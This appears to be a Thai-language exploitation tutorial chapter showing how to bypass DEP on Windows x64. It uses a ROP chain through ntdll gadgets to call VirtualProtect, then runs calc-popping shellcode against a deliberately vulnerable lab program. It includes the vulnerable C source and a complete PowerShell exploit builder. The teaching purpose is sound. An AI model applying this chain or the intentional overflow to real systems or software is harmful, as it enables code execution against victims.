---
title: ROP + VirtualProtect
order: 40
draft: true
description: ใช้ ROP ปิด DEP ด้วยมือตัวเอง แล้วกลับไปรัน shellcode
cover: /images/pwnbook/windows/stack-based/rop-virtualprotect/vp-calc.png
downloads:
  - name: win-vp.zip
    url: /downloads/pwnbook/windows/win-vp.zip
---

# บทนำ

สองบทที่แล้วเราค้างกันไว้แบบนี้ครับ

- บท `Shellcoding` → เรามี shellcode แต่รันไม่ได้เพราะ `DEP`
- บท `ROP` → เราเรียก function ได้ แต่ทำได้แค่เท่าที่โปรแกรมมีให้

บทนี้เราจะเอาสองอย่างนี้มารวมกันครับ

> [!TIP] 💡 แนวคิด
> ใช้ `ROP` ไปเรียก **`VirtualProtect`** เพื่อเปลี่ยน Permission ของ memory ที่ shellcode เราอยู่ให้เป็น `RWX` แล้วค่อยกระโดดไปรัน shellcode \
> หรือก็คือ **ปิด `DEP` ด้วยมือตัวเอง** นั่นเองครับ

ถ้าเป็นฝั่ง Linux มันก็คือการ `ROP` ไปเรียก `mprotect()` นั่นแหละ

```c
BOOL VirtualProtect(
    LPVOID lpAddress,       // rcx = address ที่จะเปลี่ยน Permission
    SIZE_T dwSize,          // rdx = ขนาด
    DWORD  flNewProtect,    // r8  = Permission ใหม่ (0x40 = PAGE_EXECUTE_READWRITE)
    PDWORD lpflOldProtect   // r9  = pointer ไว้เก็บ Permission เก่า (ต้องเขียนได้)
);
```

argument 4 ตัว แปลว่าเราต้องคุมให้ได้ทั้ง `rcx`, `rdx`, `r8` และ `r9` ครับ

----
# โจทย์

```c {5,10,11}
// vp.c
#include <stdio.h>
#include <windows.h>

char note[512];

void vuln(FILE *f) {
    char buff[32];
    fread(note, 1, sizeof(note), f);
    fread(buff, 1, 512, f);
    printf("note saved (%zu bytes)\n", strlen(note));
}

int main(int argc, char **argv) {
    FILE *f;
    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2 || !(f = fopen(argv[1], "rb"))) {
        puts("usage: vp.exe <file>");
        return 1;
    }
    vuln(f);
    return 0;
}
```

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi vp.c /Fe:vp.exe /link /DYNAMICBASE:NO /FIXED /DEBUG
```

โปรแกรมนี้อ่านไฟล์ที่เราส่งให้ครับ

- 512 bytes แรกจะถูกเก็บไว้ใน `note` ซึ่งเป็น global → **ที่วาง shellcode ของเรา** (แถมรู้ address ด้วยเพราะไม่มี `ASLR`)
- ที่เหลืออ่านใส่ `buff[32]` ยาวถึง 512 bytes → **Buffer Overflow** offset `40` เหมือนเดิม

คราวนี้ไม่มีทั้ง `win()` ไม่มีทั้ง `run()` แล้วนะครับ ต้องพึ่ง shellcode อย่างเดียวเลย

# หา Gadget (อีกรอบ)

บทที่แล้วเราเห็นกันไปแล้วว่าใน `.exe` ของเราไม่มี gadget สำหรับ `rdx`, `r8` หรือ `r9` เลย `vp.exe` ก็เหมือนกันครับ

```bash
$ ROPgadget --binary vp.exe | grep -cE ": pop (rcx|rdx|r8|r9) ; ret$"
0
```

เพราะฉะนั้นแล้วเราต้องไปหาจากที่อื่น และ ที่ที่มี gadget เยอะที่สุดก็คือ `ntdll.dll` ที่ถูกโหลดอยู่ในทุก ๆ Process ครับ

ผมเอา `ntdll.dll` จากเครื่อง Windows มาเปิดด้วย `ROPgadget` แล้วก็เจอของดีเข้าให้

```bash
$ ROPgadget --binary ntdll.dll --depth 12 | grep "pop rdx ; pop rcx ; pop r8 ; pop r9"
0x000000018008ec2f : pop rax ; pop rdx ; pop rcx ; pop r8 ; pop r9 ; pop r10 ; pop r11 ; ret
0x000000018008ec30 : pop rdx ; pop rcx ; pop r8 ; pop r9 ; pop r10 ; pop r11 ; ret
...
```

`pop` ทีเดียวครบทั้ง `rdx`, `rcx`, `r8` และ `r9` เลยครับ! gadget ตัวนี้ตัวเดียวจบเลย ^^

> [!NOTE]
> ปกติ `ROPgadget` จะหา gadget ยาวสุดแค่ 10 bytes ครับ ผมเลยต้องใส่ `--depth 12` เพิ่มเข้าไปถึงจะเห็นตัวนี้ \
> `0x18008ec2f` ที่ `ROPgadget` บอกมาคิดจาก Base ที่เขียนไว้ในไฟล์ (`0x180000000`) ครับ เพราะฉะนั้น `offset` จริง ๆ ของมันคือ `0x8ec2f` \
> และ `offset` นี้จะ **เปลี่ยนไปตาม version ของ `ntdll.dll`** ด้วยนะครับ เครื่องผมเป็น Windows Server 2022 (`10.0.20348.6016`) ถ้าเครื่องคุณ version ไม่ตรงกันก็ต้องหาใหม่

# แล้ว ASLR ล่ะ ?

> "เดี๋ยวก่อน `ntdll.dll` กับ `kernel32.dll` มันโดน `ASLR` สุ่ม Base อยู่ไม่ใช่หรอ ?"

ใช่ครับ แต่จำที่เราคุยกันในบทแรกได้ไหมครับ ว่า `ASLR` ของ Windows สุ่มแค่ **ครั้งเดียวตอน Boot**

หมายความว่า `ntdll.dll` ใน Process ของเรา กับ `ntdll.dll` ใน `vp.exe` อยู่ที่ address **เดียวกันเป๊ะ** เพราะฉะนั้นแล้วถ้าเรารันโค้ดบนเครื่องเดียวกันได้อยู่แล้ว ก็แค่ถาม address จาก Process ของตัวเองเอาเลยครับ 555

```powershell showLineNumbers=false
$ntdll    = [Win.Api]::GetModuleHandle("ntdll.dll")
$kernel32 = [Win.Api]::GetModuleHandle("kernel32.dll")
$VirtualProtect = [Win.Api]::GetProcAddress($kernel32, "VirtualProtect")
```

> [!WARNING]
> ทริคนี้ใช้ได้เฉพาะตอนที่เราอยู่ **บนเครื่องเดียวกับเป้าหมาย** เท่านั้นนะครับ (`Local Exploit`) \
> ถ้าเป็นการโจมตีจากเครื่องอื่น เราก็ยังต้องหาทาง leak address ออกมาให้ได้ก่อนเหมือนเดิม

# ROP Chain

ได้ของครบแล้วก็มาต่อ chain กันครับ คราวนี้ยาวกว่าเดิมหน่อย

```text
 buff      "A" x 40
 +0x28     ntdll+0x8ec2f     pop rax ; pop rdx ; pop rcx ; pop r8 ; pop r9 ; pop r10 ; pop r11 ; ret
 +0x30     0                 rax
 +0x38     0x1000            rdx = dwSize
 +0x40     0x1400766a0       rcx = lpAddress      (note)
 +0x48     0x40              r8  = PAGE_EXECUTE_READWRITE
 +0x50     0x140076890       r9  = lpflOldProtect (note+0x1f0)
 +0x58     0                 r10
 +0x60     0                 r11
 +0x68     0x14000105f       ret                  (Stack Alignment)
 +0x70     VirtualProtect
 +0x78     0x14000126b       add rsp, 0x28 ; ret  <- VirtualProtect จะ ret กลับมาตรงนี้
 +0x80     "B" x 0x28        (Shadow Space)
 +0xa8     0x14000105f       ret                  (Stack Alignment)
 +0xb0     0x1400766a0       note                 <- กระโดดไปหา shellcode!
 +0xb8     0x14000105f       ret
 +0xc0     ExitProcess
```

มีอยู่ 2 จุดที่ต่างจาก `ROP` บน Linux ครับ

**[1] `add rsp, 0x28 ; ret` หลัง `VirtualProtect`**

จำ `Shadow Space` ได้ไหมครับ function ของ Windows มีสิทธิ์เขียนทับ 0x20 bytes ที่อยู่เหนือ Return Address ของมันได้ตามใจชอบ ซึ่งตรงนั้นก็คือ **chain ส่วนถัดไปของเรา** นั่นเอง 😭

เพราะฉะนั้นแล้วหลังจากเรียก function ของ Windows ทุกครั้ง เราต้องเว้นที่ไว้ให้มันเขียนเล่น แล้วใช้ gadget อย่าง `add rsp, 0x28 ; ret` กระโดดข้ามไปครับ

**[2] `lpflOldProtect` ต้องชี้ไปที่ที่เขียนได้จริง ๆ**

ถ้าใส่ `0` หรือ address มั่ว ๆ ไป `VirtualProtect` จะ fail แล้ว return `0` กลับมาเฉย ๆ โดยไม่เปลี่ยน Permission ให้เลยครับ ผมเลยให้มันชี้ไปที่ท้าย ๆ ของ `note` ที่เราไม่ได้ใช้

```powershell title="exploit.ps1" {26-27,31-45}
Add-Type -Namespace Win -Name Api -MemberDefinition @'
[DllImport("kernel32")] public static extern IntPtr GetModuleHandle(string name);
[DllImport("kernel32")] public static extern IntPtr GetProcAddress(IntPtr module, string name);
'@
function p64([UInt64]$v) { [BitConverter]::GetBytes($v) }

# [1] DLL ของระบบอยู่ที่ address เดียวกันทุก Process -> ถามจาก Process ของเราเองได้เลย
$ntdll          = [Win.Api]::GetModuleHandle("ntdll.dll")
$kernel32       = [Win.Api]::GetModuleHandle("kernel32.dll")
$VirtualProtect = [Win.Api]::GetProcAddress($kernel32, "VirtualProtect").ToInt64()
$ExitProcess    = [Win.Api]::GetProcAddress($kernel32, "ExitProcess").ToInt64()

# [2] pop rax ; pop rdx ; pop rcx ; pop r8 ; pop r9 ; pop r10 ; pop r11 ; ret
$pop_all = $ntdll.ToInt64() + 0x8ec2f

# [3] address ใน vp.exe (ไม่มี ASLR)
$note    = 0x1400766a0   # char note[512]
$ret     = 0x14000105f   # ret
$add_rsp = 0x14000126b   # add rsp, 0x28 ; ret

# [4] ส่วนแรกของไฟล์: shellcode -> ไปอยู่ใน note[]
$shellcode = [IO.File]::ReadAllBytes("C:\pwn\shellcode.bin")
$file  = $shellcode + [byte[]](,0x00 * (512 - $shellcode.Length))

# [5] ส่วนที่สอง: overflow + ROP Chain
$file += [byte[]](,0x41 * 40)
$file += p64 $pop_all
$file += p64 0                  # rax
$file += p64 0x1000             # rdx = dwSize
$file += p64 $note              # rcx = lpAddress
$file += p64 0x40               # r8  = PAGE_EXECUTE_READWRITE
$file += p64 ($note + 0x1f0)    # r9  = lpflOldProtect
$file += p64 0                  # r10
$file += p64 0                  # r11
$file += p64 $ret               # Stack Alignment
$file += p64 $VirtualProtect
$file += p64 $add_rsp           # ข้าม Shadow Space
$file += [byte[]](,0x42 * 0x28)
$file += p64 $ret               # Stack Alignment
$file += p64 $note              # กระโดดไปหา shellcode
$file += p64 $ret
$file += p64 $ExitProcess

[IO.File]::WriteAllBytes("C:\pwn\vp.bin", [byte[]]$file)
```

> [!NOTE]
> `shellcode.bin` ก็คือ shellcode `WinExec("calc.exe")` ตัวเดิมจากบท [Shellcoding](/pwnbook/windows/stack-based/shellcoding/) เลยครับ ไม่ต้องแก้อะไรสักบรรทัด \
> และ เพราะว่า shellcode ของเราจบด้วย `ret` มันเลยกลับมาทำ chain ต่อจนถึง `ExitProcess` ได้ โปรแกรมจะได้ปิดตัวสวย ๆ ไม่ crash ทิ้งไว้ให้ใครสงสัย

# ดูของจริง

เหมือนเดิมครับ วาง breakpoint ไว้ที่ `ret` ของ `vuln` แล้วดู Stack

![stack](/images/pwnbook/windows/stack-based/rop-virtualprotect/vp-stack.png "ROP Chain บน Stack และ Permission ของ `note` **ก่อน** เรียก `VirtualProtect`")

chain ของเรานอนเรียงกันอยู่ครบเลยครับ ตั้งแต่ gadget ใน `ntdll` ไปจนถึง `KERNEL32!VirtualProtectStub`

ส่วนข้างล่าง `!vprot` บอกว่าตอนนี้ `note` ยังเป็น `PAGE_READWRITE` อยู่ ถ้ากระโดดไปตอนนี้ก็พังแน่นอน

ทีนี้ผมวาง breakpoint ไว้ที่ `note` แล้วปล่อยให้ chain ทำงานครับ

![rwx](/images/pwnbook/windows/stack-based/rop-virtualprotect/vp-rwx.png "**หลัง** เรียก `VirtualProtect` และ `rip` มาอยู่ที่ shellcode ของเราแล้ว")

`Protect` เปลี่ยนเป็น **`PAGE_EXECUTE_READWRITE`** แล้วครับ! และ `rip` ก็มายืนอยู่ที่บรรทัดแรกของ shellcode (`sub rsp, 28h`) พร้อมรันแล้ว

![calc](/images/pwnbook/windows/stack-based/rop-virtualprotect/vp-calc.png "DEP ก็ DEP เถอะ")

`calc.exe` เด้งขึ้นมาจาก shellcode ของเราเอง ทั้ง ๆ ที่ `DEP` ยังเปิดอยู่ครับ ^^

# ทำไมต้องลำบากขนาดนี้ ?

> "บทที่แล้วก็เด้ง calc ได้เหมือนกัน แล้วจะทำแบบนี้ให้ยุ่งยากทำไม ?"

เพราะว่าบทที่แล้วเราโชคดีที่โปรแกรมมี `run()` กับ `"calc.exe"` ให้ใช้ครับ แต่ในโลกจริงไม่มีใครใจดีขนาดนั้น

พอเรารัน shellcode ได้ เราก็ **ไม่ต้องพึ่งของในโปรแกรมอีกต่อไป** อยากทำอะไรก็เขียนเอาเองได้เลย `ROP Chain` สั้น ๆ ชุดนี้เลยเป็นเหมือนสะพานที่พาเราข้าม `DEP` ไปหา shellcode นั่นเองครับ

> [!TIP] API ตัวอื่นที่ใช้แทนกันได้
> | API | ทำอะไร |
> |:---|:---|
> | `VirtualProtect` | เปลี่ยน Permission ของ memory ที่มีอยู่แล้ว |
> | `VirtualAlloc` | ขอ memory ก้อนใหม่ที่เป็น `RWX` แล้ว copy shellcode ไปวาง |
> | `WriteProcessMemory` | copy shellcode ไปทับในที่ที่รันได้อยู่แล้ว |

ไฟล์ทั้งหมดอยู่ใน `win-vp.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
